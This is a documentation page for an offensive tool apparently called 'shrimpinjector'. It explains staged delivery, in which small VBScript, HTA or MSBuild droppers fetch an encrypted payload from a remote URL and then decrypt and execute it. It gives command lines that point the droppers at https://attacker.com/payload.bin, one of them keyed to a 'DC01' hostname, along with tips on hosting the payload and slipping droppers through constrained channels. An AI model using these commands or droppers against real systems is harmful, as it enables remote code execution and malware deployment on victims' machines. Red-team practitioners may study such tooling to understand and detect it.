# Staged Delivery

Staged delivery splits payload generation into two files: a **lightweight dropper** and a **separate encrypted payload**. The dropper fetches the payload from a URL at runtime, keeping the dropper small and allowing the payload to be changed without rebuilding.

## Supported Types

| Type | Dropper format | Fetch method |
|------|---------------|--------------|
| `msbuild` | `.csproj` | `WebClient.DownloadData()` |
| `vbscript` | `.vbs` | `MSXML2.XMLHTTP` |
| `hta` | `.hta` | `MSXML2.XMLHTTP` |

## Usage

```bash
# Staged VBScript
shrimpinjector vbscript payload.exe --staged https://attacker.com/payload.bin

# Staged HTA
shrimpinjector hta payload.exe --staged https://attacker.com/payload.bin

# Staged MSBuild
shrimpinjector msbuild payload.exe --staged https://attacker.com/payload.bin

# Staged MSBuild with environmental keying
shrimpinjector msbuild payload.exe --staged https://attacker.com/payload.bin --keying hostname=DC01
```

## Output

Each staged command produces **two files**:

1. **The dropper** (`.vbs`, `.hta`, or `.csproj`) — small file containing:
   - The decryption key (base64)
   - The AES IV (base64)
   - The staged URL
   - Fetch + decrypt + execute logic
   - **No payload data** — the dropper is lightweight

2. **The encrypted payload** (`.bin`) — raw encrypted bytes of the assembly. Host this on your web server at the staged URL.

The `.bin` file is written alongside the dropper with the same base name:
```
output/payload_staged.vbs    ← dropper
output/payload_staged.bin    ← encrypted payload (host this)
```

## Encryption Compatibility

| Encryption | MSBuild staged | VBScript staged | HTA staged |
|-----------|---------------|-----------------|------------|
| AES (default) | ✅ | ✅ | ✅ |
| XOR | ❌ | ✅ | ✅ |
| Environmental keying | ✅ | ✅ | ✅ |

MSBuild staged does not support XOR encryption. VBScript and HTA staged support both AES and XOR.

## Templates

- VBScript/HTA staged uses the `vbscript_staged.vbs` template
- MSBuild staged uses the standard `msbuild_payload.csproj` template with the `YOURSTAGEDURL` placeholder populated

## Operational Notes

- The payload `.bin` file can be changed without rebuilding the dropper, **as long as the same encryption key is used**
- The dropper is small enough to deliver through constrained channels
- Host the `.bin` file on any HTTP(S) server accessible from the target

---

**See also:** [[Payload-Types]], [[Encryption]], [[Environmental-Keying]]
